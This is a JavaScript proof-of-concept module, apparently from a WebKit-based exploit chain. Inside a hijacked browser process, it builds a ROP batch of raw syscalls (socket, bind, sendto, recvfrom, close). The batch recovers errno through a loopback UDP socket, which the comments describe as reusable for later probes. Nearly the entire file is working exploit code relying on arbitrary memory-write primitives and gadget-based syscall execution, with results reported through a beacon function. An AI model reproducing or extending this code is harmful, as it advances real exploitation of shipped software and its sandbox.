// errno capture, in-ROP (the real fix). poc_main CANNOT syscall (NATIVE_RETURN_ADDRESS),
// so errno MUST be snapshotted inside the poc_run ROP batch, before JS/WebKit clobbers TLS.
// No deref gadget exists (libkernel .text is XOM — AAR hard-faults), so we can't load *errno
// in-ROP directly. Instead: a self-addressed UDP socket carries the 4 errno bytes through the
// kernel loopback into its own recv queue, then recvfrom lands them in a stage buffer poc_main
// reads via stage_view. Single rax-capturable fd (socket:true) forwarded into bind/sendto/recvfrom;
// errno_fn's rax (&errno) forwarded into sendto's buf arg. 6-arg sendto uses r10-via-rcx stub.
//
// Self-test: close(0x7ffffff0) must set EBADF(9). If scratch == 9, errno capture WORKS and is
// reusable for every future probe. Non-destructive. Back up payload.js to a UNIQUE name first.

const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
const SYS_CLOSE = 0x6;
// AF_INET (2), SOCK_DGRAM (2) are core.js globals — do not redeclare.
const PORT = 0x3039; // 12345, big-endian in sockaddr

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function errname(n) {
  const m = { '0': 'OK(errno unset)', '1': 'EPERM', '9': 'EBADF', '13': 'EACCES', '14': 'EFAULT', '22': 'EINVAL', '38': 'ENOTSUP', '42': 'ENOPROTOOPT' };
  return m['' + n] || `errno=${n}`;
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  // sockaddr_in {127.0.0.1:PORT}: len=16, fam=AF_INET, port(BE), addr=7f 00 00 01
  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16);
  write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff);
  write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f);
  write8(sa + 5, 0x00);
  write8(sa + 6, 0x00);
  write8(sa + 7, 0x01);

  const scratch = malloc(8);
  write32(scratch, 0x5a5a5a5a); // sentinel: if unchanged, recvfrom never wrote

  const sock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  sock.socket = true; // forward rax (fd) -> arg0 of every {fd:true} call below

  const bind = poc_syscall(SYS_BIND, [0, sa, 16]);
  bind.fd = true;

  // failing syscall whose errno we want to recover (known: EBADF=9)
  const bad = poc_syscall(SYS_CLOSE, [0x7ffffff0]);

  const errcall = { address: native_context.targets.errno_fn, args: [] };

  // sendto(fd, &errno, 4, 0, &sa, 16) — connected-less, explicit dest = self
  const send = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]);
  send.fd = true;
  errcall.forward = [{ to: send, arg: 1 }]; // &errno -> sendto buf

  // recvfrom(fd, scratch, 4, 0, 0, 0)
  const recv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]);
  recv.fd = true;

  // slots: 0 getpid, 1 sock, 2 bind, 3 bad(close), 4 errno_ptr, 5 sendto, 6 recvfrom
  st = { sock: 1, bind: 2, bad: 3, errptr: 4, send: 5, recv: 6, scratch_off: scratch - backing };
  return [sock, bind, bad, errcall, send, recv];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('ERP', 'state missing'); flush_beacons(); return; }
  const fd = res32(st.sock);
  const br = res32(st.bind);
  const cr = res32(st.bad);
  const sr = res32(st.send);
  const rr = res32(st.recv);
  const errptr = stage_view.getBigUint64(RESULT_OFF + st.errptr * 8, true);
  const captured = stage_view.getUint32(st.scratch_off, true) >>> 0;

  beacon('ERP', `sock=${fd} bind=${br} close=${cr} errno_ptr=0x${errptr.toString(16)} sendto=${sr} recvfrom=${rr} captured=0x${captured.toString(16)}(${captured})`);
  flush_beacons();

  let verdict;
  if (fd < 0) verdict = 'socket() failed — AF_INET blocked in sandbox? try AF_INET6/UNIX carrier';
  else if (br !== 0) verdict = `bind() failed (ret ${br}) — port busy or bind blocked; errno capture carrier needs another transport`;
  else if (rr !== 4) verdict = `recvfrom returned ${rr} (expected 4) — loopback did not deliver synchronously; carrier unusable`;
  else if (captured === 9) verdict = 'ERRNO CAPTURE WORKS — recovered EBADF(9) from close(badfd). Reusable for all probes.';
  else if (captured === 0x5a5a5a5a) verdict = 'sentinel intact — recvfrom claimed 4 but wrote nothing (impossible-ish); inspect';
  else verdict = `captured errno=${captured}(${errname(captured)}) — expected EBADF(9); carrier works but value off, inspect`;
  beacon('ERP', `VERDICT ${verdict}`);
  flush_beacons();
}
